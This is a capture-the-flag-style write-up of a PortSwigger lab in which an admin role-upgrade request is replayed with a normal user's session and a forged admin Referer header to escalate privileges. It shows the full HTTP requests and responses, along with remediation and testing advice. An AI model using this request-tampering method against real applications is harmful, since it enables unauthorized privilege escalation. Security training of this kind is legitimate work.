# Referer-Based Access Control Bypass

## 1. Vulnerability Overview

Referer-based access control is a Broken Access Control vulnerability that occurs when an application relies on the HTTP `Referer` header to determine whether a user is authorized to perform privileged actions.

The `Referer` header indicates the page from which a request originated. However, it is client-controlled request metadata and can be manipulated using tools such as Burp Suite or Caido.

If an application checks whether a request contains an admin-page Referer instead of verifying the authenticated user's actual permissions, a normal user may be able to execute administrative functionality.

**Vulnerability Category:** Broken Access Control  
**OWASP Category:** A01:2021 – Broken Access Control  
**Lab Difficulty:** Practitioner  
**PortSwigger Lab:** Referer-based access control

## 2. Source & Sink Identification

### Source

The relevant input is the HTTP `Referer` header.

Example:

```http
Referer: https://<LAB-HOST>/admin
```

An application may incorrectly use this header as evidence that a request originated from the administrator interface.

### Sink

The privileged endpoint responsible for modifying user roles:

```http
GET /admin-roles?username=carlos&action=upgrade
```

The endpoint accepts two parameters:

- `username`: Specifies the account whose role should be modified.
- `action`: Specifies whether the account should be upgraded or downgraded.

The endpoint performs a privileged account-management operation.

## 3. Vulnerable Code Analysis

The lab's behavior indicates that access to the administrative endpoint was improperly controlled using the Referer header.

The administrator's original request contained:

```http
GET /admin-roles?username=carlos&action=upgrade HTTP/1.1
Referer: https://<LAB-HOST>/admin
Cookie: session=<ADMIN-SESSION>
```

After replacing the administrator's session with a normal user's session while retaining the admin Referer, the application still executed the privileged operation.

This suggests that the application relied on the Referer header without properly enforcing the authenticated user's administrative permissions.

A vulnerable authorization check might resemble:

```javascript
if (request.headers.referer.includes('/admin')) {
    executeAdminAction();
}
```

This is an illustrative example, not the lab's confirmed source code.

The correct approach is to verify the authenticated user's permissions on the server before executing every privileged action.

## 4. Proof of Concept (PoC)

### Step 1: Identify the administrative functionality

Log in using the supplied administrator credentials:

```text
Username: administrator
Password: admin
```

Navigate to the Admin panel and locate the user-upgrade functionality.

Select a user and capture the resulting HTTP request using Burp Suite or Caido.

The captured request was:

```http
GET /admin-roles?username=carlos&action=upgrade HTTP/1.1
Host: <LAB-HOST>
Referer: https://<LAB-HOST>/admin
Cookie: session=<ADMIN-SESSION>
```

### Step 2: Analyze the request

The request revealed:

- `/admin-roles` was responsible for role management.
- `username=carlos` identified the account being upgraded.
- `action=upgrade` triggered the role modification.
- `Referer: /admin` identified the administrative page.
- The session cookie authenticated the administrator.

The Referer header became an important point to investigate because it could potentially be manipulated independently of the authenticated user's actual role.

### Step 3: Log in as a normal user

Log out of the administrator account and authenticate using the supplied normal-user credentials:

```text
Username: wiener
Password: peter
```

Capture the normal user's session cookie.

### Step 4: Modify and replay the request

Send the previously captured administrator request to the Repeater or Replay tool.

Make the following changes:

1. Replace `username=carlos` with `username=wiener`.
2. Replace the administrator's session cookie with Wiener's session cookie.
3. Retain the original admin Referer header.

Modified request:

```http
GET /admin-roles?username=wiener&action=upgrade HTTP/1.1
Host: <LAB-HOST>
Referer: https://<LAB-HOST>/admin
Cookie: session=<WIENER-SESSION>
```

Send the modified request.

### Step 5: Analyze the response

The application returned:

```http
HTTP/1.1 302 Found
Location: /admin
```

The server responded with a redirect to the admin page.

A redirect alone does not prove that the role modification succeeded, so the next step was to follow the redirect and inspect the resulting page.

### Step 6: Verify the privilege escalation

After following the redirect, the application returned:

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
```

The response contained the following HTML:

```html
<select name='username'>
    <option value='carlos'>carlos (NORMAL)</option>
    <option value='administrator'>administrator (ADMIN)</option>
    <option value='wiener'>wiener (ADMIN)</option>
</select>
```

The `wiener` account was now displayed with the `ADMIN` role.

The lab also displayed the successful completion notification:

```text
Congratulations, you solved the lab!
```

**Result:** Successfully escalated a normal user's privileges to administrator.

## 5. Payload Breakdown

The modified request contained three important elements.

### Username parameter

```http
username=wiener
```

Identifies the account whose privileges should be upgraded.

Changing this parameter allowed the operation to target the authenticated user's own account.

### Action parameter

```http
action=upgrade
```

Invokes the role-upgrade functionality.

### Referer header

```http
Referer: https://<LAB-HOST>/admin
```

This was the critical header.

The normal user's request retained the same admin Referer as the original administrator request.

The successful privilege escalation demonstrated that the application did not properly enforce the user's actual administrative permissions.

## 6. Attack Flow

```text
Log in as Administrator
          |
          v
Open Admin Panel
          |
          v
Capture Role Upgrade Request
          |
          v
Log in as Wiener
          |
          v
Replace Admin Session
with Wiener Session
          |
          v
Change Target Username to Wiener
          |
          v
Retain Referer: /admin
          |
          v
Replay Modified Request
          |
          v
Server Executes Upgrade
          |
          v
Follow Redirect to /admin
          |
          v
Verify Wiener Has ADMIN Role
```

## 7. Impact

An attacker with a normal user account may be able to bypass administrative access controls if the application relies on the Referer header instead of enforcing proper server-side authorization.

Depending on the exposed administrative functionality, potential impacts include:

- Unauthorized privilege escalation.
- Access to administrative functionality.
- Unauthorized user and role management.
- Modification of application settings.
- Potential compromise of other application users.

The actual impact depends on the privileged actions accessible through the vulnerable endpoints.

## 8. Remediation

### 1. Implement server-side authorization

Verify the authenticated user's actual role and permissions on every privileged endpoint.

Example:

```javascript
if (authenticatedUser.role !== 'admin') {
    return forbidden();
}

executeAdminAction();
```

This is illustrative pseudocode.

### 2. Never use Referer as an authorization mechanism

The Referer header can be modified or omitted by clients. It must not be treated as proof of administrative privileges.

### 3. Enforce authorization on every endpoint

Hiding administrative links or restricting access to the admin interface is insufficient.

The backend must independently verify permissions before executing every administrative action.

### 4. Use appropriate HTTP methods

State-changing operations should not rely on GET requests.

Use appropriate methods such as POST or PATCH, together with suitable CSRF protections. Changing the HTTP method alone does not fix Broken Access Control.

## 9. Real-World Testing Methodology

During an authorized penetration test, look for this weakness in functionality that should be restricted to administrators, such as:

- User and role management.
- Account suspension and modification.
- Administrative settings.
- Content moderation.
- Restricted reporting and export functionality.

A practical testing approach:

1. Identify a privileged endpoint through application navigation, HTTP history, JavaScript files, or authorized endpoint enumeration.
2. Capture a legitimate privileged request when an authorized administrator or test account is available.
3. Replay the request using a normal user's authenticated session.
4. Retain or manipulate the Referer header to determine whether it influences the authorization decision.
5. Compare responses and verify whether the privileged operation actually executes.
6. Use an authorized test account to confirm the resulting permission change.

Always distinguish between a successful HTTP response and an actual authorization bypass.

## 10. Key Learning Points

- The Referer header identifies the page from which a request originated; it does not establish the user's permissions.
- Client-controlled headers must never replace server-side authorization checks.
- Privileged endpoints must enforce authorization independently of frontend navigation.
- Capturing legitimate administrative requests helps identify the actual endpoints and parameters used by privileged functionality.
- Replaying requests with a low-privileged session is an effective way to test for Broken Access Control.
- A redirect or HTTP 200 response is not sufficient proof of successful exploitation. Verify the actual state change.
- Always test using authorized accounts and non-destructive actions whenever possible.

**Final Takeaway:** Never trust a request's Referer header to determine whether the authenticated user is an administrator. Authorization must be based on the user's verified identity, role, and permissions on the server.
